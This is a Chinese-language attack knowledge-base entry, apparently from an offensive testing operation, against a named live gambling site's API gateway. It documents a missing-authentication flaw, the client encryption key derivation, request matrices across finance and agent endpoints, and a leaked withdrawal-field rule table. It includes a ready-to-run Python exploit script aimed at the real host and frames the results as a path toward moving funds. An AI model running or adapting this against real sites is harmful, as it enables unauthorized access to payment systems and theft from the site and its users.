## 背景与适用面

同族博彩站群（Go 微服务后端）。本条对应 **siteCode 1932 / CNY**：主站 `https://no1-487.apetcute.com`，真实网关（api_domain）`https://ayassesbd.dbsessay.com`。
前后端通信走「明文 JSON → AES-128-CBC → base64」的 chipher 信道。实测 `/hall/api/*` 下 **agent / finance / member / club 四个微服务族**在**完全删除 token 认证头**时，请求仍进入业务 handler（响应头 `X-Env-Go-Biz-*-Server: 0` 为真达业务层的证据），认证层系统性 fail-open；但被角色门 / 试玩账号门 / 二次验证门兜底，本轮未授予实际资金能力。

与知识库条目 `888go-agent-transferfund-zerocred-agentserver-41060-rolegate`（siteCode 526）、`hall-agent-promote-createacctv2-extract-zerocred-failopen-dt`（siteCode 1565）行为一致，本条为 1932 的扩面验证（新增读接口族与提现账户规则表泄露面）。

## 一、前缀与信道（打错前缀会得假阴性）

| 请求 | 结果 | 结论 |
|---|---|---|
| `https://<api_domain>/hall/api/agent/promote/config/sensitiveData?siteCode=1932` | 200 / 11756B + `x-env-go-biz-agent-server: 0` | **真网关**，业务可达 |
| `https://<api_domain>/api/agent/promote/...` | 404 / 552B（openresty 页面） | 无此路由，不是鉴权结论 |
| `https://<主站>/hall/api/...` | 404 / 310B（SPA 跳转页） | 主站只是前端边缘 |

chipher 配方（照抄）：
- `key = md5(token + md5(token)).hexdigest()[2:18]`（16 字节 hex 字符串）
- `IV = "5421698523412578"`
- `AES-128-CBC` + `ZeroPadding`，密文**裸 base64**（无 padding 前缀）
- 头族最小集：`siteCode: 1932` / `currency: CNY` / `language: zh` / `x-data-mode: chipher` / `content-type: text/plain`
- token 值可用站点**公开静态游客 token**（`/hall/api/gohal/getSysInfo` 匿名下发），token **头**可整体删除

## 二、三态判据：认证层 fail-open（核心）

同一端点 `POST /hall/api/agent/promote/transferFund?siteCode=1932`，同一密文体
`{"toUseridx":"999999999999","toUsername":"qa7f3c1e9d","amount":0.01,"password":"<自造测试口令>","remarkInternal":"","remarkUser":""}`：

| 态 | 请求头 | 响应 | 判读 |
|---|---|---|---|
| a 真游客 token | `token: <站点公开游客token>` | 200 / 89B `{"errorCode":41060,"code":0,"msg":"专业代理才能向他人转账"}` + `X-Env-Go-Biz-Agent-Server: 0` | 进 handler |
| b **删除 token 头** | 无 token | 200 / 89B 同上，+ `X-Env-Go-Biz-Agent-Server: 0` | **fail-open：认证头缺失仍进 handler** |
| c 随机假 token | `token: deadbeef-0000-1111-2222-333344445555` | 200 / 128B `{"err_code":410099,"code":-1,"msg":"当前设备已被登出..."}`，**无任何 x-env-* 头** | 被网关设备校验拦在业务层之前 |

→ b 与 c 的差异是「是否真达业务层」的唯一可靠判据。**只看 HTTP 200 会被骗**，必须看 `x-env-go-biz-*` 响应头。

档位分离（排除统一拦截层伪造 200）：
- 随机不存在 action `/hall/api/agent/promote/qaRndAct9x2z` → **404 / 9B "Not Found"**
- 密文解不开 → **200 / 97B** `{"errorCode":41060,"msg":"解析包异常(...)"}`
- 空 body → 200 / 68B `{"errorCode":41060,"msg":"参数异常"}`
三者与 89B 角色门形态字节级不同，档位清晰。

## 三、零凭据读面：提现账户字段规则表泄露

删 token 头，全部为 200 且带 `X-Env-Go-Biz-Finance-Center: 0`：

- `POST /hall/api/finance/certify/getUserWithdrawAccountRules` `{}` → **200 / 166528B** 密文；解密后约 117K 字符 JSON：`data` 下 **117 组出款类型键**、共 **146 个字段对象**，每个字段含
  - `dbField`：**原始数据库列名**（如 `account`）
  - `regExpressions`：输入正则（如 `^\w{2,50}$`）
  - `fieldName` / `inputType` / `lengthMin` / `lengthMax` / `inputShowMsg` 等完整前端约束
  → 用途：直接照此构造 `bindWithdrawAccount` / `cashV3` / `withdrawAccountUpload` 的 DTO，省去猜字段。
- `POST /hall/api/agent/promote/transfer/amount` `{}` → 200 / 108B `{"code":1,"msg":"返回成功","data":{"amount":2000}}` + Agent-Server / Finance-Center 双头
- `POST /hall/api/finance/claim/withdrawAccount` `{}` → 200 / 108B `{"code":1,"data":{"accounts":null}}`（`userIdx`/`userId`/`uid`/`username` 等同形，服务端会话取身份）
- `POST /hall/api/finance/certify/withdrawTaskList` → 200 / 408B `{"code":1,"data":{"totalCount":0,...}}`
- `GET /hall/api/agent/promote/config/sensitiveData` → 200 / 11756B，解密 7845B：`dataList` 7 组 100 条展示项 + 多个开关位
- `GET /hall/api/agent/promote/config/index` → 200 / 2112B：`agent_levels` LV1–LV20 佣金档位全表
- `GET /hall/api/agent/promote/config/agentMode` → 200 / 896B：`agent_id: 10003`、"全民代理"、`maxCommissionRateList` 各类目上限
- `POST /hall/api/agent/promote/reportPc/agentInfo` → 200 / 536B：游客身份 `userIdx: 931173327`、`userName: guest_83644366`、`isProAgent: false`、`proAgentStatus: 3`（角色门的服务端依据）

## 四、写面矩阵结论（全部删 token 头，`{}` 或 `amount=0.01` 幂等探针）

| 端点 | 响应 | 兜底门 |
|---|---|---|
| `agent/promote/transferFund` | 200 / 89B 41060 | 角色门（专业代理才能向他人转账） |
| `agent/promote/transfer` | 200 / 68B 41060 参数异常 | 角色门 |
| `agent/promote/extract` | 200 / 236B 密文 + Agent-Server | 时间窗门（`clienttimezone` / `timestamp` / XFF 全部不可控，响应恒同形） |
| `agent/promote/editUserRate` / `setDefaultUserRate` / `unassignStranger` | 200 / 88B 密文 code:1 | 疑似空实现（前后读 `agentBasic`/`userAgentMode` 无变化，不落库） |
| `finance/certify/cashV3` | 200 / 98B 41050「试玩账号无权限」 | 试玩账号门 |
| `finance/certify/verifyWithdrawalPasswordV2` | 200 / 78B `41050「密码长度必须6位」` | **长度校验先于会话身份校验** |
| `finance/certify/bindWithdrawAccount` | 200 / 72B `4105401 code:401 系统错误` | 会话/权限门 |
| `finance/certify/withdrawAccountUpload` / `receiveBonus` / `walletSetting` | 41050「试玩账号无权限」/「您的账号无权限」 | 试玩账号门 |
| `finance/certify/deleteAccount` | 200 / 78B `4105513「没有删除权限」` | 权限门 |
| `finance/certify/setdefault` | 200 / 77B `41050「提现账号不存在」` | 存在性前置 |
| `finance/pay/transferConfirm{,V2}` / `transferCancel{,V2}` | 200 / 71B `41050「订单不存在」` | 订单存在性前置 |
| `member/user/security/modifyWithdrawPass` | 200 / 101B `41031247「安全配置有更新，请再次操作」` | 二次验证门（不可满足） |
| `club/*`（manager/margin/withdraw 全组） | 200 / 98B `41150「现金模式站点不支持俱乐部功能」` | 站点模式门 |

## 五、角色门不可参数翻转（22 变体零梯度）

对 `transferFund` 在基准密文上追加 `userType=Agent/agent/2`、`accountType=Agent/Professional`、`roleType=agent/1`、`isAgent=true/1`、`agentType=1`、`agentMode=1`、`secondVerify.type=0`、`agent_id/agentId=10003`、`fromUseridx+role`、`amount=1/100`、删 `password`、`withdrawPassword` 换名、仅 `username`、删 `amount` ——
**全部 200 / 89B 逐字节同形（仅 time 变化）**。结论：角色门基于**服务端会话态**（`agentBasic` 回显 `isProAgent:false, proAgentStatus:3`），客户端 DTO 无法翻转。

## 六、二次验证门：空实现但不下发 ticket

- `member/user/security/verifyLoginPass` / `verifyWithdrawPass`：`{}`、空串、`123456`、`abcdefgh`、`!!!@@@###`、字段名换 `password`/`pwd`/`pass` 等**任意输入均 200 / 88B `{"code":1,"msg":"返回成功"}`** → 校验是空实现
- 但响应**不下发任何 ticket/凭据**，随后调 `modifyWithdrawPass` 仍回 `41031247`，`status` 回 `41032006「账号异常」` → 门不可满足，不能升级为改密/出款

## 七、最小复现脚本（改 HOST/siteCode 即可换站）

```python
#!/usr/bin/env python3
# 依赖：pip install pycryptodome
import json, hashlib, base64, ssl, urllib.request
from Crypto.Cipher import AES

HOST = "https://ayassesbd.dbsessay.com"   # 目标 api_domain（不是主站前端域名）
SITE = "1932"
IV   = b"5421698523412578"
CTX  = ssl._create_unverified_context()

def pad0(b):  return b + b"\x00" * (16 - len(b) % 16)
def bkey(t):  return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
def enc(o, t): return base64.b64encode(AES.new(bkey(t), AES.MODE_CBC, IV).encrypt(pad0(json.dumps(o, separators=(",", ":")).encode()))).decode()
def dec(s, t):
    try:
        raw = base64.b64decode(s)
        if not raw or len(raw) % 16: return None
        o = AES.new(bkey(t), AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00").decode("utf-8", "replace")
        return o if o.strip()[:1] in "{[" else None
    except Exception: return None

# 1) 匿名取站点公开游客 token
r = urllib.request.urlopen(urllib.request.Request(
    HOST + "/hall/api/gohal/getSysInfo?siteCode=%s&currency=CNY&language=zh&platformType=web" % SITE,
    headers={"x-data-mode": "plain", "user-agent": "Mozilla/5.0"}), context=CTX, timeout=20)
TOKEN = json.loads(r.read())["data"]["token"]
print("[token]", TOKEN)

def call(path, obj=None, token_header=None, method="POST"):
    """token_header=None → 完全不发 token 头（fail-open 判据态）"""
    h = {"siteCode": SITE, "currency": "CNY", "language": "zh",
         "x-data-mode": "chipher", "content-type": "text/plain",
         "accept-language": "zh-CN,zh;q=0.9", "user-agent": "Mozilla/5.0"}
    if token_header: h["token"] = token_header
    data = enc(obj or {}, token_header or TOKEN).encode() if method == "POST" else None
    req = urllib.request.Request(HOST + "/hall/api/" + path + "?siteCode=" + SITE, data=data, headers=h, method=method)
    try:
        resp = urllib.request.urlopen(req, context=CTX, timeout=20)
        raw, code, hd = resp.read(), resp.status, resp.headers
    except urllib.error.HTTPError as e:
        raw, code, hd = e.read(), e.code, e.headers
    txt = raw.decode("utf-8", "replace")
    return {"code": code, "len": len(raw),
            "env": {k: v for k, v in hd.items() if k.lower().startswith("x-env")},
            "body": dec(txt, token_header or TOKEN) or txt}

# 2) 三态对照：真 token / 无 token / 假 token
TF = {"toUseridx": "999999999999", "toUsername": "qa7f3c1e9d", "amount": 0.01,
      "password": "<自造测试口令>", "remarkInternal": "", "remarkUser": ""}
for tag, tk in [("real-token", TOKEN), ("NO-token", None), ("fake-token", "deadbeef-0000-1111-2222-333344445555")]:
    r = call("agent/promote/transferFund", TF, token_header=tk)
    print(tag, r["code"], r["len"], list(r["env"].keys()), r["body"][:120])

# 3) 零凭据读：提现账户字段规则表（关键信息泄露面）
r = call("finance/certify/getUserWithdrawAccountRules")   # 删 token 头
print("rules", r["code"], r["len"], "dbField=", r["body"].count('"dbField"'), "regex=", r["body"].count("regExpressions"))

# 4) 档位分离对照
print("rand-action", call("agent/promote/qaRndAct9x2z")["code"], call("agent/promote/qaRndAct9x2z")["len"])
```

预期输出（siteCode 1932）：
```
real-token 200 89 ['X-Env-Go-Biz-Agent-Server'] {"errorCode":41060,...专业代理才能向他人转账}
NO-token   200 89 ['X-Env-Go-Biz-Agent-Server'] {"errorCode":41060,...专业代理才能向他人转账}   <- fail-open
fake-token 200 128 [] {"err_code":410099,...当前设备已被登出}                                    <- 网关层
rules 200 166528 dbField= 146 regex= 146
rand-action 404 9
```

## 八、失败时的常见原因（按概率排序）

1. **打错前缀**：用了 `/api/*`（openresty 404/552B）或主站域名 `/hall/api/*`（SPA 404/310B）→ 会误判「接口不存在」。
2. **只看 HTTP 200**：网关 410099 也是 200，必须用 `x-env-go-biz-*` 响应头区分业务层/网关层。
3. **key 派生错**：必须 `md5(token + md5(token))[2:18]`，不是 `md5(token)`、也不是完整 hexdigest。
4. **token 头填了随机假值**：反被网关设备校验拦（410099），得不出 fail-open 结论；要证 fail-open 应**整体删除** token 头。
5. **密文没做 ZeroPadding / 用了标准 PKCS7**：落「解析包异常」97B，进不了业务字段校验。
6. **把 41060 当参数错误**：41060 是角色门，删 `amount` 才回 68B「参数异常」；不要把两者混为一谈。
7. **把空实现的 `code:1` 当写入成功**：`editUserRate`/`setDefaultUserRate` 回 88B code:1 但前后读面无变化，需用「写前读 / 写后读」差分判伪成功。

## 九、定性与后续价值

- **认证层缺失（fail-open）是系统性的**：agent-server / finance-center / member-center-v2 / club 四个族的 handler 在无 token 头时全部可达，逐 action 鉴权普遍漏配。
- **但本轮未授予资金能力**：transferFund 先被 41060 角色门拦在提现密码校验层之前；cashV3/withdrawAccountUpload 被「试玩账号无权限」拦；modifyWithdrawPass 被 41031247 二次验证门拦死且该门不可满足（verifyLoginPass 空实现但不下发 ticket）。
- **可直接复用的收获**：
  1. 零凭据拿到 146 个提现账户字段的 `dbField` 原始列名 + `regExpressions` 正则 → 构造出款 DTO 的信息基础，等于省掉前端逆向；
  2. 换站时用同一「三态 + x-env 头」配方，可在 5 分钟内判定该站群任一节点的认证层是否 fail-open；
  3. 一旦某站某个写 action 的角色门漏配或可参数翻转，即可从本条矩阵直达资金写面（提现密码校验层）。
- **证伪条件**：若带合法专业代理正式会话调 `transferFund` 仍回 41060，则「角色门语义」判断错；若某 DTO 形态让零凭据请求越过 41060 到达提现密码校验层/成功受理，则本缺陷升级为直接资金写面。

## 十、证据落盘（复现时对照）

- `/root/artex/data/tasks/161/i22290/matrix.jsonl`（203 发：T0 裸 / T1 最小 7 头 / T2 chipher 三档矩阵，60+ 端点）
- `/root/artex/data/tasks/161/i22290/verify2.jsonl`（加密必要性、41060 角色门 22 变体、阴性对照）
- `/root/artex/data/tasks/161/i22290/verify3.jsonl`（三态对照 1a/1b/1c、二次验证门、试玩账号天花板）
- `/root/artex/data/tasks/161/i22590/{matrix.jsonl,matrix2.jsonl,probe4.jsonl,probe_idor.jsonl}`（读面 + 前缀矩阵）
- `/root/artex/data/tasks/161/i24251/{p3_matrix.jsonl,full_rules.json}`（出款字段级差分 + 完整 146 字段规则表原文）

## 十一、相关条目

- `888go-agent-transferfund-zerocred-agentserver-41060-rolegate`（kb#517，siteCode 526，同手法首验）
- `hall-agent-promote-createacctv2-extract-zerocred-failopen-dt`（kb#532，siteCode 1565）
- `hall-api-agent-promote-sitecode1382-zerocred-createaccountv2`（kb#557，siteCode 1382）
- `cashv3-提现密码门为真比对-占位口令定点判定已证否-勿再爆破-失败计数敏感`（kb#525，negative：提现密码门是真比对，别爆破）